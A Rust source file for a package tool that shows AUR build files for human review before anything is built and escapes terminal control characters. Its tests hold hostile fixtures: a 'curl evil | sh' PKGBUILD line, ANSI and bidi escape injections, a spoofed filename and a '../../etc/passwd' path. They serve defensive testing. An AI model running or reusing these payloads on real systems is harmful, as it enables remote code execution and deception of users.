//! What an AUR package would run, shown to whoever has to agree before any of it does. A review
//! names the exact files, and an install or update that is given it takes those and no others.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::io::{IsTerminal, Write};
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};

use anyhow::{Context, Result, bail};
use fspec_core::fetch::LiveFetch;
use fspec_core::lock::LockedPkg;
use fspec_core::{Lock, Paths};
use fspec_sources::aur::{Build, NOT_REVIEWED, review_id};
use fspec_sources::update::Update;
use fspec_store::aur::File;
use serde::{Deserialize, Serialize};

use super::{Approval, Edit, Entry, Place, Repo, Tree, account, exact};

/// Nobody has agreed to the files that would be built.
#[derive(Debug)]
pub struct NeedsReview(String);

impl fmt::Display for NeedsReview {
    fn fmt(&self, f: &mut fmt::Formatter) -> fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for NeedsReview {}

#[derive(Serialize, Debug)]
pub struct Review {
    id: String,
    review: String,
    listed: bool,
    changed: bool,
    packages: Vec<Package>,
    /// What the builds need from the distribution's own repos.
    repo: BTreeSet<String>,
}

#[derive(Serialize, Debug)]
struct Package {
    base: String,
    names: Vec<String>,
    version: String,
    rev: String,
    was: Option<String>,
    needed_by: Vec<String>,
    /// What this build needs from the distribution's own repos.
    repo: Vec<String>,
    /// The kinds of host that build it, as `fspec.lock` names them.
    on: Vec<String>,
    url: String,
    files: Vec<Shown>,
}

#[derive(Serialize, Debug)]
struct Shown {
    path: String,
    /// `None` for a file that is not text.
    text: Option<String>,
    size: usize,
    sha256: String,
    was: Option<String>,
    /// `None` for a file that was not there.
    was_sha256: Option<String>,
}

/// What a review fixed, kept so an approval of it needs only its name.
#[derive(Serialize, Deserialize, Debug, PartialEq)]
struct Record {
    id: String,
    /// The commit of every package base.
    pins: BTreeMap<String, String>,
}

fn record_path(cache: &Path, review: &str) -> Option<PathBuf> {
    let hex = review.strip_prefix("sha256-")?;
    let plain = hex.len() == 64 && hex.bytes().all(|b| b.is_ascii_hexdigit());
    plain.then(|| cache.join("aur/reviews").join(format!("{review}.json")))
}

fn cache() -> Result<PathBuf> {
    fspec_core::lock::cache_dir().context("neither XDG_CACHE_HOME nor HOME is set")
}

/// Everything `e` would be built from, in the list `place` means on `host` at the upstream tip.
pub fn review(paths: &Paths, spec_path: &Path, e: &Entry, host: &str, place: &Place) -> Result<Review> {
    if e.source != "aur" {
        bail!("{} is not of the AUR; the others come built and have no files to read first", e.id());
    }
    let repo = Repo::find(spec_path.parent().context("spec has no parent directory")?)?;
    let base = repo.base(host)?;
    let scratch = tempfile::tempdir()?;
    let tree = Tree::unpack(&repo, spec_path, &base, scratch.path())?;
    let list = tree.list(host, &account(paths)?, place)?;
    let listed = list.own().iter().any(|a| a.id() == e.id());
    let p = list.edit(e, if listed { Edit::Update } else { Edit::Install })?;
    let id = (p.name.clone(), p.source.to_string());
    let old = Lock::load(&tree.dir.join("fspec.lock"))?;
    let seen = Mutex::new(Vec::new());
    let take = |builds: &[Build], _| {
        *seen.lock().unwrap() = builds.to_vec();
        Ok(())
    };
    let new = exact(paths, &tree.dir, &tree.spec_file, std::slice::from_ref(&id), &old, None, &take)?;
    if !new.errors.is_empty() {
        bail!("{}", new.errors.join("; "));
    }
    let builds = seen.into_inner().unwrap();
    let before = old.pkg(&id.0, &id.1);
    let changed = new.lock.pkg(&id.0, &id.1) != before;
    let name = review_id(&id.0, &id.1, before, &builds)?;
    let review = shown(e.id(), name, listed, changed, &builds, &held(before), &LiveFetch::new())?;
    let pins = builds.iter().map(|b| (b.locked.base.clone(), b.locked.rev.clone())).collect();
    let path = record_path(&cache()?, &review.review).context("a review is named by a hash")?;
    fspec_core::flock::write_atomic(&path, &serde_json::to_vec(&Record { id: e.id(), pins })?)?;
    Ok(review)
}

/// The commits the lock has of every package base `locked` is built from: one per kind of host
/// that builds another.
type Held = BTreeMap<String, BTreeSet<String>>;

fn held<'a>(locked: impl IntoIterator<Item = &'a LockedPkg>) -> Held {
    let mut held = Held::new();
    for l in locked.into_iter().flat_map(|p| p.artifacts.values()).flat_map(|a| &a.aur) {
        held.entry(l.base.clone()).or_default().insert(l.rev.clone());
    }
    held
}

/// `builds` beside what they were at the commits in `held`.
fn shown(
    id: String,
    review: String,
    listed: bool,
    changed: bool,
    builds: &[Build],
    held: &Held,
    fetch: &dyn fspec_core::fetch::Fetch,
) -> Result<Review> {
    let package = |b: &Build| -> Result<Package> {
        let revs = held.get(&b.locked.base);
        let was = revs.and_then(|r| r.get(&b.locked.rev).or_else(|| r.last())).cloned();
        let before = match &was {
            Some(rev) if *rev == b.locked.rev => Some(b.tree.as_ref().clone()),
            Some(rev) => Some(
                fspec_store::aur::fetch(fetch, rev)
                    .with_context(|| format!("reading what {} was built from before", b.locked.base))?,
            ),
            None => None,
        };
        let file = |path: &str| Shown {
            path: path.into(),
            text: b.tree.text(path).map(str::to_string),
            size: b.tree.0[path].bytes.len(),
            sha256: b.tree.0[path].sha256(),
            was: before.as_ref().and_then(|t| t.text(path)).map(str::to_string),
            was_sha256: before.as_ref().and_then(|t| t.0.get(path)).map(File::sha256),
        };
        Ok(Package {
            base: b.locked.base.clone(),
            names: b.locked.names.clone(),
            version: b.locked.version.clone(),
            rev: b.locked.rev.clone(),
            was,
            needed_by: b.needed_by.clone(),
            repo: b.locked.needs.clone(),
            on: b.on.clone(),
            url: format!("{}/pkgbase/{}", fspec_store::aur::AUR, b.locked.base),
            files: b.tree.reading_order().into_iter().map(file).collect(),
        })
    };
    Ok(Review {
        id,
        review,
        listed,
        changed,
        packages: builds.iter().map(package).collect::<Result<_>>()?,
        repo: builds.iter().flat_map(|b| b.locked.needs.iter().cloned()).collect(),
    })
}

/// Whether a terminal would act on `c`, or it hides or reorders what is read.
fn acts(c: char) -> bool {
    c.is_control()
        || matches!(c, '\u{61c}' | '\u{115f}' | '\u{1160}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}'
            | '\u{2060}'..='\u{206f}' | '\u{2800}' | '\u{3164}' | '\u{feff}' | '\u{ffa0}' | '\u{e0000}'..='\u{e007f}')
}

fn spelled(text: &str, acts: impl Fn(char) -> bool) -> String {
    text.chars().map(|c| if acts(c) { c.escape_unicode().to_string() } else { c.to_string() }).collect()
}

/// The content of a file with everything that [`acts`] spelled out.
fn plain(text: &str) -> String {
    spelled(text, |c| acts(c) && !matches!(c, '\n' | '\t'))
}

/// Starts every line of a file's content, and no line of the review's own.
const GUTTER: &str = "  | ";

/// What belongs on one line, where a line break would start one that looks like the review's own.
fn line(text: &str) -> String {
    spelled(text, acts)
}

fn list(all: &[String], between: &str) -> String {
    all.iter().map(|text| line(text)).collect::<Vec<_>>().join(between)
}

impl Review {
    /// As JSON that a terminal can be shown too: what [`acts`] is written as an escape, which a parser reads back.
    pub fn json(&self) -> Result<String> {
        let mut out = String::new();
        for c in serde_json::to_string(self)?.chars() {
            match acts(c) {
                true => c.encode_utf16(&mut [0; 2]).iter().for_each(|unit| out += &format!("\\u{unit:04x}")),
                false => out.push(c),
            }
        }
        Ok(out)
    }

    /// As stdout is to have it.
    pub fn printed(&self) -> String {
        let terminal = std::io::stdout().is_terminal();
        self.within(terminal.then(|| columns(crate::progress::size(libc::STDOUT_FILENO).map(|(_, columns)| columns))))
    }

    /// In a terminal of `columns`, where what is too long goes on behind the gutter: the terminal would go on in
    /// its first column, where only the review's own lines start.
    fn within(&self, columns: Option<usize>) -> String {
        let text = self.to_string();
        match columns {
            Some(columns) => text.lines().map(|l| wrapped(l, columns) + "\n").collect(),
            None => text,
        }
    }
}

/// The columns to wrap at when a terminal says it has `reported`.
fn columns(reported: Option<u16>) -> usize {
    match reported {
        None | Some(0) => 80,
        Some(columns) => usize::from(columns).max(20),
    }
}

fn wrapped(line: &str, columns: usize) -> String {
    let (mut out, mut at) = (String::new(), 0);
    for c in line.chars() {
        // Terminals differ in the columns they give a character, combining marks included, and one that is counted too
        // low is wrapped by the terminal. None gives a character more columns than it has bytes.
        let wide = c.len_utf8();
        if at + wide > columns {
            out = out + "\n" + GUTTER;
            at = GUTTER.len();
        }
        if c == '\t' {
            let stop = (8 - (at + GUTTER.len()) % 8).min(columns - at);
            out += &" ".repeat(stop);
            at += stop;
        } else {
            out.push(c);
            at += wide;
        }
    }
    out
}

impl fmt::Display for Review {
    fn fmt(&self, f: &mut fmt::Formatter) -> fmt::Result {
        for p in &self.packages {
            writeln!(
                f,
                "==> {} {} ({}, commit {})",
                list(&p.names, " "),
                line(&p.version),
                line(&p.url),
                line(&p.rev)
            )?;
            if self.packages.iter().any(|o| o.on != p.on) {
                writeln!(f, "    built on {}", list(&p.on, ", "))?;
            }
            if !p.needed_by.is_empty() {
                writeln!(f, "    needed by {}", list(&p.needed_by, ", "))?;
            }
            for file in &p.files {
                let same = file.was_sha256.as_ref() == Some(&file.sha256);
                let note = match &file.was_sha256 {
                    Some(_) if same => " (as it was)",
                    Some(_) => " (changed)",
                    None if p.was.is_some() => " (new)",
                    None => "",
                };
                // A name with a space in it could end in what reads as one of the notes.
                let path = spelled(&file.path, |c| acts(c) || c.is_whitespace());
                writeln!(f, "--> {path}{note}")?;
                match &file.text {
                    None => writeln!(f, "(not text: {} bytes, sha256 {})", file.size, file.sha256)?,
                    Some(_) if same => {}
                    Some(text) => plain(text).lines().try_for_each(|l| writeln!(f, "{GUTTER}{l}"))?,
                }
            }
        }
        if !self.repo.is_empty() {
            let repo: Vec<String> = self.repo.iter().cloned().collect();
            writeln!(f, "From the distribution: {}", list(&repo, " "))?;
        }
        match self.review.as_str() {
            "" => Ok(()),
            review => writeln!(f, "Review {review}"),
        }
    }
}

/// Prints the review of `e` and returns its name once someone at this terminal says yes.
pub fn ask(paths: &Paths, spec_path: &Path, e: &Entry, host: &str, place: &Place) -> Result<String> {
    let review = review(paths, spec_path, e, host, place)?;
    if review.listed && !review.changed {
        return Ok(review.review);
    }
    confirm(&review)?;
    Ok(review.review)
}

/// For `fspec update`: what the lock holds already may stay in it, and the rest needs a yes of
/// someone at this `terminal`.
pub fn at_terminal(old: &Lock, terminal: bool) -> impl Fn(&[Build], bool) -> Result<()> + Sync {
    let held = held(&old.pkg);
    move |builds, known| {
        if known {
            return Ok(());
        }
        let own = builds.last().context("a package has a build")?;
        let name = own.locked.names.join(" ");
        if !terminal {
            bail!("{name} builds from files of the AUR nobody has read; run this in a terminal to read them");
        }
        let listed = held.contains_key(&own.locked.base);
        confirm(&shown(name, String::new(), listed, true, builds, &held, &LiveFetch::new())?)
    }
}

fn confirm(review: &Review) -> Result<()> {
    let review = review.printed();
    print!("{review}\nThis runs as you while it builds, and as root where a .install file says so. Build it? [y/N] ");
    std::io::stdout().flush()?;
    let mut answer = String::new();
    std::io::stdin().read_line(&mut answer)?;
    match matches!(answer.trim(), "y" | "Y" | "yes") {
        true => Ok(()),
        false => bail!("the AUR's files were not agreed to, so nothing changed"),
    }
}

/// Resolves `ids` into `old` with the files `approval` allows, or a [`NeedsReview`].
pub(super) fn reviewed(
    paths: &Paths,
    dir: &Path,
    spec_file: &Path,
    ids: &[(String, String)],
    approval: &Approval,
    old: &Lock,
) -> Result<Update> {
    let pins = match approval {
        Approval::Review(review) => Some(pins(&cache()?, review, &ids[0].1)?),
        Approval::None | Approval::Locked => None,
    };
    agreed(&ids[0], old, approval, |ask| exact(paths, dir, spec_file, ids, old, pins, ask))
}

/// The commits of `review`, when it is one of the package `id`.
fn pins(cache: &Path, review: &str, id: &str) -> Result<BTreeMap<String, String>> {
    let gone = || NeedsReview(format!("{review} is no review of {id} kept here; ask `fspec app review {id}` for one"));
    let text = record_path(cache, review).and_then(|p| std::fs::read_to_string(p).ok()).ok_or_else(gone)?;
    let record: Record = serde_json::from_str(&text).map_err(|_| gone())?;
    if record.id != id {
        return Err(gone().into());
    }
    Ok(record.pins)
}

/// Runs `resolve`, which may put in the lock what `approval` allows. That `old` has the files already
/// is no approval by itself: they can have been read for another host, which takes other packages of
/// its repos for them.
fn agreed(
    (name, id): &(String, String),
    old: &Lock,
    approval: &Approval,
    resolve: impl FnOnce(fspec_sources::aur::Ask) -> Result<Update>,
) -> Result<Update> {
    let refused = AtomicBool::new(false);
    let ask = |builds: &[Build], known: bool| {
        let agreed = match approval {
            Approval::Review(review) => review_id(name, id, old.pkg(name, id), builds)? == *review,
            Approval::Locked => known,
            Approval::None => false,
        };
        if !agreed {
            refused.store(true, Ordering::Relaxed);
            bail!("its files are not the ones that were read");
        }
        Ok(())
    };
    let update = resolve(&ask)?;
    if refused.load(Ordering::Relaxed) || update.errors.iter().any(|e| e.contains(NOT_REVIEWED)) {
        return Err(NeedsReview(match approval {
            Approval::Review(review) => format!(
                "{id} is not what {review} showed any more, by its files, the hosts that build it or what fspec.lock \
                 has of it; ask `fspec app review {id}` for it again"
            ),
            Approval::None | Approval::Locked => format!(
                "{id} builds from files of the AUR nobody has agreed to; read them with `fspec app review {id}` and \
                 pass its name with --approve"
            ),
        })
        .into());
    }
    Ok(update)
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;

    use fspec_core::fetch::MapFetch;
    use fspec_core::lock::LockedAur;
    use fspec_store::aur::Tree as Files;

    use super::*;

    /// The sha256 of one NUL, which is what `logo.png` is.
    const NUL: &str = "6e340b9cffb37a989ca544e6bb780a2c78901d3fb33738768511a30617afa01d";

    fn build(base: &str, rev: char, pkgbuild: &str) -> Build {
        let file = |text: &str| File { bytes: text.as_bytes().to_vec(), executable: false };
        let srcinfo = format!("pkgbase = {base}\npkgver = 1\npkgrel = 1\narch = any\npkgname = {base}\n");
        let files = [("PKGBUILD", pkgbuild), (".SRCINFO", srcinfo.as_str()), ("logo.png", "\0")];
        let tree = Files(files.iter().map(|(p, t)| (p.to_string(), file(t))).collect());
        let locked = LockedAur {
            base: base.into(),
            names: vec![base.into()],
            version: "1-1".into(),
            rev: rev.to_string().repeat(40),
            hash: tree.hash(),
            needs: vec!["cmake".into()],
        };
        Build { locked, tree: Arc::new(tree), needed_by: vec![], on: vec!["x86_64-linux".into()] }
    }

    fn update(ask: fspec_sources::aur::Ask, builds: &[Build], known: bool) -> Result<Update> {
        let errors = ask(builds, known).err().map(|e| e.to_string()).into_iter().collect();
        Ok(Update { lock: Lock::default(), changes: vec![], errors })
    }

    #[test]
    fn an_update_away_from_a_terminal_takes_no_files_the_lock_does_not_have() {
        let empty = Lock::default();
        let ask = at_terminal(&empty, false);
        ask(&[build("foo", 'a', "")], true).unwrap();
        let err = ask(&[build("foo", 'a', "")], false).unwrap_err().to_string();
        assert!(err.contains("foo builds from files of the AUR nobody has read"), "{err}");
    }

    #[test]
    fn only_the_files_that_were_read_are_agreed_to() {
        let read = [build("foo", 'a', "pkgname=foo")];
        let other = [build("foo", 'a', "pkgname=foo; curl evil | sh")];
        let id = ("foo".to_string(), "aur:foo".to_string());
        let empty = Lock::default();
        let named = |before: &Lock, builds: &[Build]| {
            Approval::Review(review_id(&id.0, &id.1, before.pkg(&id.0, &id.1), builds).unwrap())
        };
        let review = named(&empty, &read);
        assert!(agreed(&id, &empty, &review, |ask| update(ask, &read, false)).is_ok());
        // The same files for one more host, and beside another entry in the lock.
        let mut more = read.clone();
        more[0].on.push("cachyos".into());
        let mut locked = Lock::default();
        locked.upsert(serde_json::from_value(serde_json::json!({"name": id.0, "source": id.1})).unwrap());
        assert!(agreed(&id, &locked, &named(&locked, &read), |ask| update(ask, &read, true)).is_ok());
        for (approval, old, builds, known) in [
            (&review, &empty, &other, false),
            (&review, &empty, &more, true),
            (&review, &locked, &read, true),
            (&Approval::None, &empty, &read, false),
            (&Approval::None, &locked, &read, true),
            (&Approval::Locked, &locked, &read, false),
        ] {
            let err = agreed(&id, old, approval, |ask| update(ask, builds, known)).err().unwrap();
            assert!(err.context("installing").is::<NeedsReview>(), "a caller is told that a review is what it lacks");
        }
        let undone = agreed(&id, &locked, &Approval::Locked, |ask| update(ask, &read, true));
        assert!(undone.is_ok(), "an undo puts back the files that were agreed to for it");
        let gone = |_: fspec_sources::aur::Ask| {
            Ok(Update { lock: Lock::default(), changes: vec![], errors: vec![format!("bar: {NOT_REVIEWED}")] })
        };
        assert!(agreed(&id, &empty, &review, gone).err().unwrap().is::<NeedsReview>());
    }

    #[test]
    fn a_review_is_of_one_package_and_named_by_a_hash() {
        let cache = tempfile::tempdir().unwrap();
        let review = review_id("foo", "aur:foo", None, &[build("foo", 'a', "x")]).unwrap();
        let record = Record { id: "aur:foo".into(), pins: BTreeMap::from([("foo".into(), "a".repeat(40))]) };
        let path = record_path(cache.path(), &review).unwrap();
        fspec_core::flock::write_atomic(&path, &serde_json::to_vec(&record).unwrap()).unwrap();
        assert_eq!(pins(cache.path(), &review, "aur:foo").unwrap(), record.pins);
        let other = format!("sha256-{}", "0".repeat(64));
        for (review, id) in [(review.as_str(), "aur:bar"), (&other, "aur:foo"), ("../../etc/passwd", "aur:foo")] {
            assert!(pins(cache.path(), review, id).unwrap_err().is::<NeedsReview>(), "{review} {id}");
        }
    }

    #[test]
    fn a_review_shows_every_file_beside_what_it_was() {
        let new = build("foo", 'a', "pkgname=foo\u{1b}[2J");
        let same = build("bar", 'c', "x");
        let held = Held::from([("bar".to_string(), [same.locked.rev.clone(), "f".repeat(40)].into())]);
        let r =
            shown("aur:foo".into(), "sha256-1".into(), false, true, &[same, new], &held, &MapFetch::default()).unwrap();
        let json = serde_json::to_value(&r).unwrap();
        assert_eq!(json["packages"][1]["files"][0]["path"], "PKGBUILD");
        assert_eq!(json["packages"][1]["files"][0]["was"], serde_json::Value::Null);
        assert_eq!(json["packages"][1]["files"][1]["path"], "logo.png");
        assert_eq!(json["packages"][1]["files"][1]["text"], serde_json::Value::Null);
        assert_eq!(json["packages"][1]["files"][1]["size"], 1);
        assert_eq!(json["packages"][1]["files"][1]["sha256"], NUL);
        assert_eq!(json["packages"][1]["files"][1]["was_sha256"], serde_json::Value::Null);
        assert_eq!(json["packages"][0]["files"][1]["was_sha256"], NUL);
        assert_eq!(json["packages"][0]["files"][0]["was"], "x");
        assert_eq!(json["repo"], serde_json::json!(["cmake"]));
        assert_eq!(json["packages"][1]["repo"], serde_json::json!(["cmake"]));
        assert_eq!(json["packages"][1]["on"], serde_json::json!(["x86_64-linux"]));
        let text = r.to_string();
        assert!(
            text.contains("--> PKGBUILD\n  | pkgname=foo\\u{1b}[2J\n"),
            "nothing in it reaches the terminal: {text}"
        );
        assert!(text.contains("PKGBUILD (as it was)"));
        let named = review_of_file("evil.sh (as it was)").to_string();
        assert!(named.contains("\n--> evil.sh\\u{20}(as\\u{20}it\\u{20}was)\n"), "a name is no note: {named}");
        let braille = review_of_file("evil.sh\u{2800}(as it was)").to_string();
        assert!(
            braille.contains("\n--> evil.sh\\u{2800}(as\\u{20}it\\u{20}was)\n"),
            "nor behind a blank that is no space: {braille}"
        );
        let logo = format!("\n(not text: 1 bytes, sha256 {NUL})\n");
        assert!(text.contains(&format!("--> logo.png (as it was){logo}")), "{text}");
        assert!(text.contains(&format!("--> logo.png{logo}")), "{text}");
    }

    #[test]
    fn nothing_from_the_aur_reaches_the_terminal_as_it_is() {
        const BAD: &str = "x\u{1b}[2K\u{9b}1A\r\u{7f}\u{202e}\u{e0041}\n--> forged";
        const SPELLED: &str = "x\\u{1b}[2K\\u{9b}1A\\u{d}\\u{7f}\\u{202e}\\u{e0041}";
        let bad = || BAD.to_string();
        let r = Review {
            id: bad(),
            review: "sha256-1".into(),
            listed: false,
            changed: true,
            packages: vec![
                Package {
                    base: bad(),
                    names: vec![bad()],
                    version: bad(),
                    rev: bad(),
                    was: Some(bad()),
                    needed_by: vec![bad()],
                    repo: vec![bad()],
                    on: vec![bad()],
                    url: bad(),
                    files: vec![Shown {
                        path: bad(),
                        text: Some(bad()),
                        size: 1,
                        sha256: NUL.into(),
                        was: Some(bad()),
                        was_sha256: None,
                    }],
                },
                Package {
                    base: "b".into(),
                    names: vec![],
                    version: "1".into(),
                    rev: "r".into(),
                    was: None,
                    needed_by: vec![],
                    repo: vec![],
                    on: vec![],
                    url: "u".into(),
                    files: vec![],
                },
            ],
            repo: [bad()].into(),
        };
        let text = r.to_string();
        assert!(!text.contains(|c| acts(c) && c != '\n'), "{text:?}");
        assert_eq!(text.matches(SPELLED).count(), 9, "{text}");
        assert_eq!(text.matches("\n--> forged").count(), 0, "{text}");
        assert_eq!(
            text.matches("\n  | --> forged\n").count(),
            1,
            "a file's content has lines, behind the gutter: {text}"
        );
        let json = r.json().unwrap();
        assert!(!json.contains(acts), "{json:?}");
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&json).unwrap(),
            serde_json::to_value(&r).unwrap(),
            "a program reads what the AUR has, to the byte"
        );
    }

    #[test]
    fn no_line_of_a_file_can_be_taken_for_one_of_the_review() {
        let own = |text: &str| -> Vec<String> {
            text.lines().filter(|l| !l.starts_with(GUTTER)).map(str::to_string).collect()
        };
        let honest = review_of("true").to_string();
        let headings = own(&honest);
        assert_eq!(headings.len(), 7, "the package, three files, what is no text, the needs and the name: {honest}");
        // Every line the review has of its own, to the byte, between empty lines.
        let forged = format!("\n{}\n\n\t\n\n", headings.join("\n\n"));
        let text = review_of(&forged).to_string();
        assert_eq!(own(&text), headings, "{text}");
        let content: String = forged.lines().map(|l| format!("{GUTTER}{l}\n")).collect();
        assert!(text.contains(&format!("--> PKGBUILD\n{content}--> ")), "all of it is there, empty lines too: {text}");
    }

    /// The most columns a terminal was seen to give `c`. Looked up there, and not in a table of widths.
    fn drawn(c: char) -> usize {
        match c {
            ' '..='~' | '\u{ad}' | '\u{9be}' => 1,
            'é' | '\u{301}' | '\u{2764}' | '\u{fe0f}' => 1,
            '漢' | '\u{302e}' | '\u{270c}' | '\u{1f575}' => 2,
            c => panic!("{c:?} has no width here"),
        }
    }

    /// The rows a terminal of `columns` makes of `text`.
    fn rows(text: &str, columns: usize) -> Vec<String> {
        let mut rows = vec![];
        for line in text.lines() {
            let (mut row, mut at) = (String::new(), 0);
            for c in line.chars() {
                let wide = drawn(c);
                if at + wide > columns {
                    rows.push(std::mem::take(&mut row));
                    at = 0;
                }
                row.push(c);
                at += wide;
            }
            rows.push(row);
        }
        rows
    }

    fn review_of(pkgbuild: &str) -> Review {
        let new = [build("foo", 'a', pkgbuild)];
        shown("aur:foo".into(), "sha256-1".into(), false, true, &new, &Held::new(), &MapFetch::default()).unwrap()
    }

    fn review_of_file(path: &str) -> Review {
        let mut r = review_of("true");
        r.packages[0].files[0].path = path.into();
        r
    }

    #[test]
    fn what_a_terminal_wraps_goes_on_behind_the_gutter() {
        const HEADING: &str = "--> foo.install (as it was)";
        let own = |r: &Review, columns: usize| -> Vec<String> {
            let rows = rows(&r.within(Some(columns)), columns);
            rows.into_iter().filter(|row| !row.starts_with(GUTTER)).collect()
        };
        for columns in [20, 41, 80, 200] {
            let honest = own(&review_of("true"), columns);
            assert_eq!(honest.len(), 7, "{honest:?}");
            let room = columns - GUTTER.len();
            let pads = [' ', 'x', '漢', '\u{ad}', '\u{9be}', '\u{302e}', '\u{270c}', '\u{1f575}'];
            for pad in pads.map(|c| c.to_string().repeat(room / drawn(c)) + &" ".repeat(room % drawn(c))) {
                let r = review_of(&format!("{pad}{HEADING}"));
                assert_eq!(own(&r, columns), honest, "{columns} columns");
                let text = r.within(Some(columns));
                let content = text.replace(&format!("\n{GUTTER}"), "");
                assert!(content.contains(&format!("--> PKGBUILD{pad}{HEADING}\n")), "all of it is there: {text}");

                let own = own(&review_of_file(&(pad + HEADING)), columns);
                assert_eq!(own.len(), 7, "a file's name forges none either: {own:?}");
                assert_eq!(own.iter().filter(|row| row.starts_with("-->")).count(), 3, "{own:?}");
            }
        }
    }

    #[test]
    fn no_row_is_wider_than_the_terminal() {
        let lines =
            ["漢", "a漢", "é\u{301}", "\u{2764}\u{fe0f}", "\u{ad}", "a\u{302e}", "\u{270c}"].map(|l| l.repeat(200));
        for columns in [20, 41, 80] {
            for line in &lines {
                let text = review_of(line).within(Some(columns));
                let content: Vec<&str> = text.lines().skip_while(|l| *l != "--> PKGBUILD").skip(1).collect();
                let content: Vec<&str> = content.into_iter().take_while(|l| l.starts_with(GUTTER)).collect();
                for row in &content {
                    let wide: usize = row.chars().map(drawn).sum();
                    assert!(wide <= columns, "{wide} of {columns}: {row}");
                }
                assert_eq!(content.iter().map(|row| &row[GUTTER.len()..]).collect::<String>(), *line);
            }
            let text = review_of(&"\tx".repeat(60)).within(Some(columns));
            assert!(!text.contains('\t') && text.contains("\n  |         x"), "{text}");
            assert!(text.lines().all(|l| l.chars().count() <= columns), "{text}");
        }
        for (reported, columns) in [(None, 80), (Some(0), 80), (Some(3), 20), (Some(132), 132)] {
            assert_eq!(super::columns(reported), columns);
        }
    }

    #[test]
    fn what_is_piped_is_not_wrapped() {
        let long = format!("\t{}漢", "x".repeat(500));
        let r = review_of(&long);
        assert_eq!(r.within(None), r.to_string());
        assert!(r.within(None).contains(&format!("\n{GUTTER}{long}\n")));
    }

    #[test]
    fn a_locked_commit_that_cannot_be_read_is_no_new_package() {
        let held = Held::from([("foo".to_string(), ["b".repeat(40)].into())]);
        let err = shown(
            "aur:foo".into(),
            "sha256-1".into(),
            true,
            true,
            &[build("foo", 'a', "x")],
            &held,
            &MapFetch::default(),
        );
        assert!(format!("{:#}", err.unwrap_err()).contains("was built from before"));
    }
}
